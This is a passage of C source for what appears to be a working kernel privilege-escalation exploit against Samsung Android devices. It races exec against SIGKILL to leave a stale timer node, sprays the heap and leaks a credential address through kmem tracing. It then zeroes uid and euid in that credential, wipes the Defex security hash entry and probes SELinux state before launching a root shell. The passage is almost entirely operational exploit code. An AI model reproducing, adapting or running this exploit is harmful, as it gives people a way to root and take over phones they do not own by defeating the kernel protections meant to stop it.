    payload = malloc(SOCKBUF);
    if (!payload) park_forever("payload alloc failed");
    build_zero(payload, off, target);

    ensure_pool();
    ensure_raw();
    per = g_pool_n / SPRAY_THREADS;
    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    for (int i = 0; i < SPRAY_THREADS; i++) {
        args[i].payload = payload;
        args[i].sock_first = i * per;
        args[i].sock_count = per;
        args[i].cpu = i;
        args[i].idx = i;
        atomic_store(&g_spray_tids[i], -1);
        if (pthread_create(&th[i], NULL, spray_thread, &args[i]) == 0)
            started++;
    }

    /*
     * Release the target while the spray threads are armed but idle.  The
     * exec/fatal-signal race on CPU 2 must not compete with spray callers:
     * the kill has to land between de_thread() and the timer cleanup.
     */
    if (g_timer_go_w >= 0) {
        ssize_t wn;
        int werr = 0;

        do
            wn = write(g_timer_go_w, "x", 1);
        while (wn < 0 && errno == EINTR);
        if (wn != 1)
            werr = errno;
        close(g_timer_go_w);
        g_timer_go_w = -1;
        if (wn != 1) {
            atomic_store(&g_stop_spray, 1);
            atomic_store(&g_burst2, 1);
            for (int i = 0; i < started; i++)
                pthread_join(th[i], NULL);
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            free(payload);
            logf("[-] plant%d timer go failed errno=%d; retryable\n",
                 tag, werr);
            return;
        }
    }

    siginfo_t si;
    if (wait_zombie(T, &si)) {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < started; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        logf("[-] plant%d no zombie; holding child\n", tag);
        kill(T, SIGKILL);
        g_held++;
        free(payload);
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
           tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED) {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < started; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        if (si.si_code == CLD_EXITED) {
            int st = 0;

            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        free(payload);
        return;
    }

    /*
     * The target is now a zombie: the failed exec left the armed timer node
     * in tsk->posix_cputimers and exit_itimers() released the k_itimer.
     * Start phase 1 now, then release phase 2 the moment the victim page
     * reaches the buddy allocator.
     */
    {
        char cb[32];

        /*
         * begin_new_exec() renames the task to the exec filename only after
         * exec_mmap() succeeds.  A zombie still named "yexec" proves the
         * exec failed after de_thread(), i.e. the stale-node window was hit.
         */
        proc_comm(T, cb, sizeof(cb));
        logf("[diag] plant%d zombie comm=%s", tag, cb);
    }
    atomic_store(&g_burst, 1);
    long t1 = now_ms();

    while (!hit && now_ms() - t1 < 15000) {
        for (int cpu = 0; cpu < 8 && !hit; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++) {
                if (!hit && ev_page_alloc_ours(&evs[j], slab_pfn))
                    hit = 1;
                if (!free_seen && evs[j].type == EV_MM_PAGE_FREE &&
                    evs[j].order == 1 && evs[j].pfn == slab_pfn) {
                    free_seen = 1;
                    atomic_store(&g_burst2, 1);
                }
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < started; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++) {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
        int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

        for (int j = 0; j < k; j++)
            if (ev_page_alloc_ours(&evs[j], slab_pfn))
                hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit) {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        g_held++;
        free(payload);
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->V = V; res->A = V + 0x78; res->slab_pfn = slab_pfn; res->ok = 1;
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw, struct ev *evs,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode)
{
    for (int attempt = 0; attempt < 4; attempt++) {
        int go[2], st[2];
        pid_t p;
        long n;
        int c, hello = 0;
        unsigned long long R = 0, site = 0;

        if (pipe(go) || pipe(st))
            return 0;
        p = fork();
        if (p == 0) {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                char *const av[] = { (char *)"/proc/self/exe", (char *)"wait",
                                     (char *)(shell_mode ? "shell" : "verify"), NULL };
                char *const ep[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0) {
            close(go[0]); close(go[1]); close(st[0]); close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        trace_start();
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
        for (int i = 0; i < c; i++) {
            if (evs[i].type == EV_KMEM_CACHE_ALLOC && evs[i].pid == (int)p &&
                evs[i].req == CRED_REQ && evs[i].alloc == CRED_ALLOC &&
                (!CRED_SITE_LOW21 ||
                 (evs[i].site & 0x1fffff) == CRED_SITE_LOW21)) {
                R = evs[i].ptr;
                site = evs[i].site;
                break;
            }
        }
        if (R) {
            struct pollfd pf = { .fd = st[0], .events = POLLIN };

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO) {
                logf("[cred] attempt=%d child=%d R=%#llx site=%#llx "
                       "site_low=%#llx recs=%d\n",
                       attempt, p, R, site, site & 0x1fffff, c);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d failed\n",
               attempt, p, R, hello, c);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

static int wait_child_main(int shell_mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    (void)signal(SIGPIPE, SIG_IGN);
    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (rep.uid != 0) {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid is not 0: cred write did not land\n");
        _exit(3);
    }

    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
           rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    /*
     * On the KDP kernels the exec cred can already carry euid 0, so a
     * denied setuid(0) is not fatal as long as the effective uid is 0.
     */
    if (rep.setuid_ret != 0 && rep.reuid != 0) {
        logf("[-] setuid(0) failed and euid is not 0; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

        if (shell_mode) {
            char *const av[] = { (char *)"sh", (char *)"-i", NULL };

            execve("/system/bin/sh", av, envp);
        } else {
            char *const av[] = { (char *)"sh", (char *)"-c",
                (char *)"id; cat /proc/self/attr/current; "
                        "echo ROOT_SHELL_OK", NULL };

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

static int read_int_file(const char *path)
{
    char b[32] = {0};
    int fd = open(path, O_RDONLY);
    ssize_t n;

    if (fd < 0)
        return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    return n > 0 ? atoi(b) : -1;
}

static int selinux_enforcing(void)
{
    return read_int_file("/sys/fs/selinux/enforce");
}

static void proc_comm(pid_t pid, char *buf, size_t n)
{
    char path[64];
    int fd;

    buf[0] = 0;
    snprintf(path, sizeof(path), "/proc/%d/comm", pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return;
    if (read(fd, buf, n - 1) < 0)
        buf[0] = 0;
    close(fd);
    buf[n - 1] = 0;
}

static int child_uid(pid_t c)
{
    char path[64], line[256];
    int v = -1;
    FILE *f;

    snprintf(path, sizeof(path), "/proc/%d/status", c);
    f = fopen(path, "r");
    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "Uid:", 4)) {
            (void)sscanf(line + 4, "%d", &v);
            break;
        }
    }
    fclose(f);
    return v;
}

/*
 * Samsung KDP keeps every committed credential in the hypervisor-owned
 * cred_jar_ro cache, and commit_creds() frees the writable cred_jar object.
 * The only cred that is simultaneously live and writable is bprm->cred,
 * allocated by prepare_exec_creds() before begin_new_exec() and committed at
 * the very end of the exec.  A non-leader thread blocks in de_thread()
 * waiting for the old leader's exit_state; holding that leader at
 * PTRACE_EVENT_EXIT keeps bprm->cred live for as long as the timer plant
 * needs.  The plant then zeroes uid/gid in that object and releasing the
 * leader makes commit_creds() copy uid 0 into cred_jar_ro.
 */

struct evict {
    pid_t pid;
    int etid;
    int tid_r, tgo_w, go_w, st_r;
    int attached;
};

static int g_ev_tid_w = -1;
static int g_ev_tgo_r = -1;

static void *evict_exec_thread(void *x)
{
    char c;
    int tid = (int)syscall(SYS_gettid);

    pin(g_cpu);
    prctl(PR_SET_NAME, "evcred", 0, 0, 0);
    if (write(g_ev_tid_w, &tid, sizeof(tid)) != sizeof(tid))
        _exit(140);
    if (read(g_ev_tgo_r, &c, 1) != 1)
        _exit(141);
    close(g_ev_tgo_r);
    g_ev_tgo_r = -1;
    {
        char *const av[] = { (char *)"/proc/self/exe", (char *)"wait",
                             (char *)((long)x ? "shell" : "verify"), NULL };
        char *const ep[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

        execve("/proc/self/exe", av, ep);
    }
    _exit(142);
}

static void evict_close_fds(struct evict *ev)
{
    if (ev->tid_r >= 0) { close(ev->tid_r); ev->tid_r = -1; }
    if (ev->tgo_w >= 0) { close(ev->tgo_w); ev->tgo_w = -1; }
    if (ev->go_w >= 0) { close(ev->go_w); ev->go_w = -1; }
    if (ev->st_r >= 0) { close(ev->st_r); ev->st_r = -1; }
}

static void evict_abort(struct evict *ev)
{
    if (ev->tgo_w >= 0) {
        (void)write(ev->tgo_w, "x", 1);
        close(ev->tgo_w);
        ev->tgo_w = -1;
    }
    if (ev->pid > 0) {
        if (ev->attached) {
            (void)ptrace(PTRACE_DETACH, ev->pid, 0, 0);
            ev->attached = 0;
        }
        (void)kill(ev->pid, SIGKILL);
        (void)waitpid(ev->pid, NULL, 0);
        ev->pid = -1;
    }
    evict_close_fds(ev);
}

static int evict_start(struct evict *ev, int shell_mode)
{
    int tid[2], tgo[2], go[2], st[2];
    pid_t X;
    pthread_t th;
    int stt = 0;

    memset(ev, 0, sizeof(*ev));
    ev->pid = -1;
    ev->tid_r = ev->tgo_w = ev->go_w = ev->st_r = -1;
    if (pipe(tid) || pipe(tgo) || pipe(go) || pipe(st)) {
        logf("[-] evict: pipe failed\n");
        return -1;
    }
    X = fork();
    if (X < 0) {
        logf("[-] evict: fork failed\n");
        return -1;
    }
    if (X == 0) {
        int g2, s2;

        close(tid[0]); close(tgo[1]); close(go[1]); close(st[0]);
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(143);
        close(go[0]); close(st[1]);
        if (dup2(g2, 3) != 3 || dup2(s2, 4) != 4)
            _exit(143);
        close(g2); close(s2);
        g_ev_tid_w = tid[1];
        g_ev_tgo_r = tgo[0];
        if (pthread_create(&th, NULL, evict_exec_thread,
                           (void *)(long)shell_mode))
            _exit(144);
        for (;;)
            pause();
    }
    close(tid[1]); close(tgo[0]); close(go[0]); close(st[1]);
    ev->pid = X;
    ev->tid_r = tid[0];
    ev->tgo_w = tgo[1];
    ev->go_w = go[1];
    ev->st_r = st[0];
    if (read(ev->tid_r, &ev->etid, sizeof(ev->etid)) != sizeof(ev->etid)) {
        logf("[-] evict: no thread id\n");
        evict_abort(ev);
        return -1;
    }
    logf("[+] evict pid=%d etid=%d\n", X, ev->etid);

    usleep(20000);
    if (ptrace(PTRACE_ATTACH, X, 0, 0) < 0) {
        logf("[-] evict: attach failed errno=%d\n", errno);
        evict_abort(ev);
        return -1;
    }
    ev->attached = 1;
    if (waitpid(X, &stt, 0) != X || !WIFSTOPPED(stt)) {
        logf("[-] evict: attach status=%#x\n", stt);
        evict_abort(ev);
        return -1;
    }
    if (ptrace(PTRACE_SETOPTIONS, X, 0, PTRACE_O_TRACEEXIT) < 0 ||
        ptrace(PTRACE_CONT, X, 0, 0) < 0) {
        logf("[-] evict: ptrace setup failed errno=%d\n", errno);
        evict_abort(ev);
        return -1;
    }
    return 0;
}

static void dump_task_state(pid_t pid, int tid, const char *tag)
{
    char path[80], line[192];
    char state[32] = "?", sigpnd[32] = "?", shdpnd[32] = "?", tracer[16] = "?";
    int threads = -1;
    FILE *f;

    snprintf(path, sizeof(path), "/proc/%d/task/%d/status", pid, tid);
    f = fopen(path, "r");
    if (!f) {
        logf("[diag] %s: tid %d gone errno=%d\n", tag, tid, errno);
        return;
    }
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "State:", 6))
            (void)sscanf(line + 6, " %31s", state);
        else if (!strncmp(line, "SigPnd:", 7))
            (void)sscanf(line + 7, " %31s", sigpnd);
        else if (!strncmp(line, "ShdPnd:", 7))
            (void)sscanf(line + 7, " %31s", shdpnd);
        else if (!strncmp(line, "TracerPid:", 10))
            (void)sscanf(line + 10, " %15s", tracer);
        else if (!strncmp(line, "Threads:", 8))
            (void)sscanf(line + 8, " %d", &threads);
    }
    fclose(f);
    logf("[diag] %s: state=%s sigpnd=%s shdpnd=%s tracer=%s threads=%d\n",
         tag, state, sigpnd, shdpnd, tracer, threads);
}

static int evict_stall(struct evict *ev)
{
    char c = 'x';
    int stt = 0;
    long t0;

    trace_start();
    if (write(ev->tgo_w, &c, 1) != 1) {
        logf("[-] evict: exec go failed errno=%d\n", errno);
        trace_stop();
        return -1;
    }
    close(ev->tgo_w);
    ev->tgo_w = -1;
    t0 = now_ms();
    for (;;) {
        pid_t w = waitpid(ev->pid, &stt, WNOHANG);

        if (w == ev->pid)
            break;
        if (w < 0 && errno != EINTR) {
            logf("[-] evict: waitpid errno=%d\n", errno);
            trace_stop();
            return -1;
        }
        if (now_ms() - t0 > 8000) {
            logf("[-] evict: leader did not reach exit stop\n");
            trace_stop();
            return -1;
        }
        usleep(1000);
    }
    if (!WIFSTOPPED(stt) || WSTOPSIG(stt) != SIGTRAP ||
        ((stt >> 16) & 0xff) != PTRACE_EVENT_EXIT) {
        logf("[-] evict: leader status=%#x (no exit stop)\n", stt);
        trace_stop();
        return -1;
    }
    {
        unsigned long msg = 0;

        (void)ptrace(PTRACE_GETEVENTMSG, ev->pid, 0, &msg);
        logf("[+] evict: leader held at PTRACE_EVENT_EXIT st=%#x "
             "exitcode=%#lx\n", stt, msg);
    }
    dump_task_state(ev->pid, ev->etid, "held");
    return 0;
}

static unsigned long long evict_leak(struct evict *ev, unsigned char *raw,
                                     struct ev *evs)
{
    long n = read_cpu(g_cpu, raw, 48u << 20);
    int c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
    unsigned long long R = 0, site = 0;
    int nr = 0, nsame = 0;

    for (int i = 0; i < c; i++) {
        if (evs[i].type != EV_KMEM_CACHE_ALLOC || evs[i].pid != ev->etid ||
            evs[i].req != CRED_REQ || evs[i].alloc != CRED_ALLOC)
            continue;
        nr++;
        if (g_cred_site && evs[i].site != g_cred_site)
            continue;
        nsame++;
        if (!R) {
            R = evs[i].ptr;
            site = evs[i].site;
        }
    }
    trace_stop();
    logf("[evict] cred alloc matches=%d site_hits=%d R=%#llx site=%#llx "
         "recs=%d\n", nr, nsame, R, site, c);
    return R;
}

static int evict_finish(struct evict *ev, int *landed)
{
    struct child_report rep;
    struct pollfd pf = { .fd = ev->st_r, .events = POLLIN };
    int hello = 0;
    ssize_t rn;

    *landed = 0;
    dump_task_state(ev->pid, ev->etid, "pre-release");
    if (ev->attached) {
        if (ptrace(PTRACE_DETACH, ev->pid, 0, 0) < 0) {
            logf("[-] evict: detach failed errno=%d\n", errno);
            return -1;
        }
        ev->attached = 0;
    }
    if (poll(&pf, 1, 10000) > 0 &&
        read(ev->st_r, &hello, sizeof(hello)) == sizeof(hello) &&
        hello == CHILD_HELLO) {
        logf("[+] evict: exec child running, waking it\n");
        if (write(ev->go_w, "A", 1) == 1) {
            pf.fd = ev->st_r;
            pf.events = POLLIN;
            if (poll(&pf, 1, 10000) > 0) {
                memset(&rep, 0, sizeof(rep));
                rn = read(ev->st_r, &rep, sizeof(rep));
                if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC) {
                    logf("[+] evict: child uid=%d euid=%d setuid(0)=%d "
                         "errno=%d resuid=%d/%d/%d\n",
                         rep.uid, rep.euid, rep.setuid_ret,
                         rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
                    if (rep.uid == 0 &&
                        (rep.setuid_ret == 0 || rep.reuid == 0))
                        *landed = 1;
                } else {
                    logf("[!] evict: child report missing (n=%zd)\n", rn);
                }
            }
        } else {
            logf("[!] evict: child wake write failed errno=%d\n", errno);
        }
    } else {
        logf("[-] evict: no hello from exec child\n");
        dump_task_state(ev->pid, ev->pid, "post-release");
    }
    close(ev->go_w); ev->go_w = -1;
    close(ev->st_r); ev->st_r = -1;
    if (ev->pid > 0) {
        int stt = 0;

        for (int i = 0; i < 40; i++) {
            pid_t w = waitpid(ev->pid, &stt, WNOHANG);

            if (w == ev->pid) {
                logf("[+] evict: child exit status=%#x\n", stt);
                break;
            }
            usleep(50000);
        }
        ev->pid = -1;
    }
    evict_close_fds(ev);
    return *landed ? 0 : -1;
}

static unsigned long long calibrate_cred_site(unsigned char *raw,
                                              struct ev *evs)
{
    unsigned long long cand[32] = {0};
    int hits[32] = {0}, nc = 0, c, made = 0;
    int me = getpid();
    long n;

    trace_start();
    for (int i = 0; i < 8; i++)
        if (syscall(SYS_setuid, syscall(SYS_getuid)) == 0)
            made++;
    usleep(2000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    c = n > 0 ? parse_events(raw, (size_t)n, evs, 300000) : 0;
    for (int i = 0; i < c; i++) {
        int k, f = 0;

        if (evs[i].type != EV_KMEM_CACHE_ALLOC || evs[i].pid != me ||
            evs[i].req != CRED_REQ || evs[i].alloc != CRED_ALLOC)
            continue;
        for (k = 0; k < nc; k++)
            if (cand[k] == evs[i].site) { hits[k]++; f = 1; break; }
        if (!f && nc < 32) { cand[nc] = evs[i].site; hits[nc] = 1; nc++; }
    }
    {
        int best = -1;

        for (int k = 0; k < nc; k++)
            if (best < 0 || hits[k] > hits[best])
                best = k;
        if (best >= 0 && hits[best] >= 2) {
            g_cred_site = cand[best];
            logf("[cred-site] live=%#llx hits=%d made=%d recs=%d\n",
                 g_cred_site, hits[best], made, c);
            return g_cred_site;
        }
    }
    logf("[cred-site] calibration failed made=%d sites=%d recs=%d\n",
         made, nc, c);
    return 0;
}

static int evict_plant_target(unsigned long long target, unsigned char *raw,
                              struct ev *evs, const char *what)
{
    for (int p = 0; p < 3; p++) {
        struct plant_res r;

        memset(&r, 0, sizeof(r));
        logf("[+] evict plant %s %d/3 target=%#llx\n", what, p + 1, target);
        run_plant(target, 1, &r, raw, evs);
        reset_pool();
        if (r.ok)
            return 0;
    }
    return -1;
}

static int run_rocred_flow(unsigned char *raw, struct ev *evs, int shell_mode)
{
    int landed = 0, evict_only = getenv("CVE98260_EVICT_ONLY") != NULL;

    calibrate_cred_site(raw, evs);
    prefill_timers(PREFILL_TIMERS);

    /*
     * Exactly one victim per boot.  The 12:50 panic happened while the
     * second victim's euid plant was being released, after the first
     * victim's two plants had already been reaped.  Never retry a victim
     * in the same boot; a rebuild needs a fresh reboot.
     */
    for (int attempt = 0; attempt < 1 && !landed; attempt++) {
        struct evict ev;
        unsigned long long R;

        if (evict_start(&ev, shell_mode))
            continue;
        if (evict_stall(&ev)) {
            evict_abort(&ev);
            continue;
        }
        R = evict_leak(&ev, raw, evs);
        if (!R) {
            logf("[-] evict: no bprm cred captured\n");
            evict_abort(&ev);
            continue;
        }
        logf("[+] evict attempt %d: bprm cred=%#llx uid=%#llx euid=%#llx\n",
             attempt + 1, R, R + CRED_UID_OFF, R + CRED_EUID_OFF);
        if (evict_only) {
            logf("[+] evict-only: releasing without any plant\n");
            evict_finish(&ev, &landed);
            return 0;
        }
        if (evict_plant_target(R + CRED_UID_OFF, raw, evs, "uid")) {
            logf("[-] evict: uid/gid plant never landed; aborting victim\n");
            evict_abort(&ev);
            continue;
        }
        /*
         * KDP copies the complete struct cred into cred_jar_ro at commit
         * time, so euid has to be zero as well; zeroing uid alone would
         * leave the effective uid at 2000 when setuid() is denied by
         * SELinux policy.
         */
        if (evict_plant_target(R + CRED_EUID_OFF, raw, evs, "euid"))
            logf("[!] evict: euid/egid plant never landed; releasing anyway\n");
        /*
         * Samsung Defex PED records the pre-exec creds (uid 2000) for this
         * tgid in creds_fast_hash[].  After commit_creds() installs the
         * uid-0 cred, the first enforced syscall sees the stored 2000 and
         * SIGKILLs the victim.  Erase the record while the exec thread is
         * still blocked in de_thread(); the check then takes the no-record
         * path, whitelists root and installs the uid-1 sentinel.
         */
        if (cve98260_active_profile->defex_creds_fast_hash && ev.pid > 0 &&
            ev.pid <= 32768) {
            unsigned long long slot =
                cve98260_active_profile->defex_creds_fast_hash + g_slide +
                (unsigned long long)ev.pid * 8ULL;

            if (evict_plant_target(slot, raw, evs, "defex"))
                logf("[!] evict: defex hash plant never landed (pid=%d)\n",
                     ev.pid);
            else
                logf("[+] evict: defex creds_fast_hash[%d] cleared\n", ev.pid);
        } else {
            logf("[!] evict: defex slot unavailable (pid=%d base=%#llx)\n",
                 ev.pid, cve98260_active_profile->defex_creds_fast_hash);
        }
        logf("[+] evict: zero writes done; releasing exec\n");
        evict_finish(&ev, &landed);
    }
    if (!landed)
        logf("[-] exec-victim flow failed; refusing same-boot retry "
             "(reboot before trying again)\n");
    return landed ? 0 : 1;
}

static int uid0_worker_main(int argc, char **argv)
{
    unsigned char *raw;
    struct ev *evs;
    int shell_mode = 0, leak_only = 0, probe_ids = 0, page_test = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 && !strcmp(argv[2], "shell"));

    if (argc > 1 && !strcmp(argv[1], "shell"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "--probe-ids"))
        probe_ids = 1;
    if (argc > 1 && !strcmp(argv[1], "pagelifetime"))
        page_test = 1;

    raw = malloc(48u << 20);
    evs = malloc(sizeof(*evs) * 400000);
    if (!raw || !evs) return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu")) g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        int pc = vuln_precheck("uid0", argc, argv, 1, 0);
        if (pc == CVE98260_PRECHECK_EXIT_OK)
            return 0;
        if (pc != 0)
            return 2;
    }
    if (!cve98260_active_profile) {
        printf("[-] no matching kernel profile\n");
        return 2;
    }

    pin(g_cpu);
    if (probe_ids) {
        int ok = cve98260_trace_ids_init(g_cpu, 1, 1);

        logf("[trace-ids] probe %s\n", ok == 0 ? "ok" : "failed");
        return ok == 0 ? 0 : 1;
    }
    if (cve98260_trace_ids_init(g_cpu, leak_only, 0) != 0) {
        logf("[-] trace event id probe failed\n");
        return 1;
    }
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    enable_events();
    /* Samsung boots with a 7 KB/CPU ring; 512 timer allocations do not fit. */
    wr(TR "/buffer_size_kb", "8192");
    kick_rss();
    usleep(50000);

    g_base = calibrate_base(raw, evs);
    if (!g_base) { logf("[-] base calibration failed\n"); return 1; }
    if (page_test)
        return page_lifetime_test(raw, evs);
    if (cve98260_active_profile->kdp_ro_cred && !leak_only &&
        !getenv("CVE98260_PRIM_PROBE")) {
        int rc = run_rocred_flow(raw, evs, shell_mode);

        if (g_held)
            park_forever("failed plants hold zombies");
        return rc ? 1 : 0;
    }
    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, evs, &C, &go_fd, &st_fd, shell_mode);
    if (!R) { logf("[-] cred leak failed\n"); return 1; }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + CRED_UID_OFF);
    if (leak_only) {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    ensure_pool();
    ensure_raw();

    struct plant_res r;
    int probe = getenv("CVE98260_PRIM_PROBE") != NULL;
    int total = probe ? 8 : 6;
    int landed = 0, prim_ok = 0;
    if (probe)
        logf("[diag] pre-probe selinux=%d perf_paranoid=%d\n",
             selinux_enforcing(),
             read_int_file("/proc/sys/kernel/perf_event_paranoid"));
    for (int a = 0; a < total && !landed; a++) {
        int held0 = g_held;
        int is_sel = probe && a == 2;
        int is_perf = probe && a == 3;
        unsigned long long target = is_sel
            ? cve98260_active_profile->selinux_state + g_slide - 7
            : is_perf ? PERF_PARANOID_STATIC + g_slide
            : R + CRED_UID_OFF;

        memset(&r, 0, sizeof(r));
        logf("[+] plant attempt %d/%d%s target=%#llx slide=%#llx\n",
             a + 1, total, is_sel ? " [selinux-probe]" :
             is_perf ? " [perf-probe]" : "", target, g_slide);
        run_plant(target, 1, &r, raw, evs);
        reset_pool();
        if (!r.ok) {
            if (g_held > held0)
                park_forever("failed plant holds a zombie");
            logf("[-] plant %d did not complete; retrying\n", a + 1);
            continue;
        }
        if (is_sel || is_perf) {
            int enf = selinux_enforcing();
            int par = read_int_file("/proc/sys/kernel/perf_event_paranoid");

            logf("[diag] after plant %d: selinux=%d perf_paranoid=%d\n",
                 a + 1, enf, par);
            if ((is_sel && enf == 0) || (is_perf && par == 0))
                prim_ok = 1;
        } else {
            int u = child_uid(C);

            logf("[diag] child real uid after plant %d: %d\n", a + 1, u);
            if (u == 0)
                landed = 1;
            else
                logf("[-] write did not land after plant %d; retrying\n",
                     a + 1);
        }
    }
    if (probe)
        logf("[diag] primitive probe: %s\n",
             prim_ok ? "WRITE LANDED" : "no probe write seen");
    if (!landed) {
        logf("[-] no observed cred write after %d plants\n", total);
        logf("[!] waking child anyway to report the failure\n");
    }
    {
        char path[64], line[256];
        FILE *sf;

        snprintf(path, sizeof(path), "/proc/%d/status", C);
        sf = fopen(path, "r");
        if (sf) {
            while (fgets(line, sizeof(line), sf)) {
                if (!strncmp(line, "Uid:", 4) ||
                    !strncmp(line, "Gid:", 4))
                    logf("[diag] child %s", line);
                if (!strncmp(line, "Uid:", 4))
                    break;
            }
            fclose(sf);
        }
    }
    logf("[+] cred write landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = { .fd = st_fd, .events = POLLIN };
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC) {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                   rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                   rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        } else {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}

int main(int argc, char **argv)
{
    cve_lifecycle_ignore_signals();
